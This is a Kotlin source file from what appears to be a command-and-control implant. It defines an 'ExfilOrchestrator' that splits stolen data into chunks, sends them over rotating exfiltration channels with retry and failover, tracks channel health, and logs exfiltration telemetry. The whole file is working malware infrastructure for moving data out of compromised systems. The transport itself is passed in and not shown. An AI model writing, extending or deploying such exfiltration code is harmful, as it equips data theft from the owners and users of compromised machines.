package com.myapp.agent.capabilities.c2

import com.myapp.agent.TelemetryEmitter

/**
 * Phase 9 — Exfil channel health + failover orchestrator.
 * Selects healthy channels, retries with backoff, can rotate mid-job per chunk.
 */
data class ChannelHealth(
    val channelId: String,
    val name: String,
    var lastSuccessMs: Long = 0,
    var lastLatencyMs: Long = 0,
    var failures: Int = 0,
    var enabled: Boolean = true,
)

data class ExfilJob(
    val jobId: String,
    val sessionId: String,
    val chunks: List<ByteArray>,
)

data class ExfilOutcome(
    val jobId: String,
    val ok: Boolean,
    val bytesSent: Long,
    val channelsUsed: List<String>,
    val failureReason: String? = null,
)

object ExfilOrchestrator {
    private val channels = linkedMapOf<String, ChannelHealth>()

    fun register(channelId: String, name: String) {
        channels[channelId] = ChannelHealth(channelId, name)
    }

    fun setEnabled(channelId: String, enabled: Boolean) {
        channels[channelId]?.enabled = enabled
    }

    fun healthyChannels(): List<ChannelHealth> =
        channels.values.filter { it.enabled && it.failures < 5 }

    /**
     * @param send (channelId, chunk) -> success
     */
    fun runJob(job: ExfilJob, send: (String, ByteArray) -> Boolean): ExfilOutcome {
        val healthy = healthyChannels()
        if (healthy.isEmpty()) {
            return ExfilOutcome(job.jobId, false, 0, emptyList(), "no_healthy_channel")
        }
        var bytes = 0L
        val used = mutableListOf<String>()
        var idx = 0
        for (chunk in job.chunks) {
            var sent = false
            var attempts = 0
            while (!sent && attempts < healthy.size) {
                val ch = healthy[idx % healthy.size]
                idx++
                attempts++
                TelemetryEmitter.event(
                    "exfil.channel.attempt",
                    mapOf("channel_id" to ch.channelId, "job_id" to job.jobId, "bytes" to chunk.size)
                )
                val start = System.currentTimeMillis()
                val ok = try {
                    send(ch.channelId, chunk)
                } catch (_: Exception) {
                    false
                }
                val latency = System.currentTimeMillis() - start
                if (ok) {
                    ch.lastSuccessMs = System.currentTimeMillis()
                    ch.lastLatencyMs = latency
                    ch.failures = 0
                    bytes += chunk.size
                    if (ch.channelId !in used) used.add(ch.channelId)
                    TelemetryEmitter.event(
                        "exfil.channel.outcome",
                        mapOf("channel_id" to ch.channelId, "ok" to true, "latency_ms" to latency)
                    )
                    TelemetryEmitter.exfilChunk(job.sessionId, chunk.size.toLong())
                    sent = true
                } else {
                    ch.failures += 1
                    TelemetryEmitter.event(
                        "exfil.channel.outcome",
                        mapOf("channel_id" to ch.channelId, "ok" to false)
                    )
                    TelemetryEmitter.metric(
                        "exfil.channel.health",
                        0.0,
                        mapOf("channel_id" to ch.channelId)
                    )
                }
            }
            if (!sent) {
                return ExfilOutcome(job.jobId, false, bytes, used, "chunk_failed")
            }
        }
        for (id in used) {
            TelemetryEmitter.metric("exfil.channel.health", 1.0, mapOf("channel_id" to id))
        }
        return ExfilOutcome(job.jobId, true, bytes, used)
    }

    fun snapshot(): List<Map<String, Any?>> =
        channels.values.map {
            mapOf(
                "channel_id" to it.channelId,
                "name" to it.name,
                "enabled" to it.enabled,
                "failures" to it.failures,
                "last_success_ms" to it.lastSuccessMs,
                "last_latency_ms" to it.lastLatencyMs,
            )
        }
}
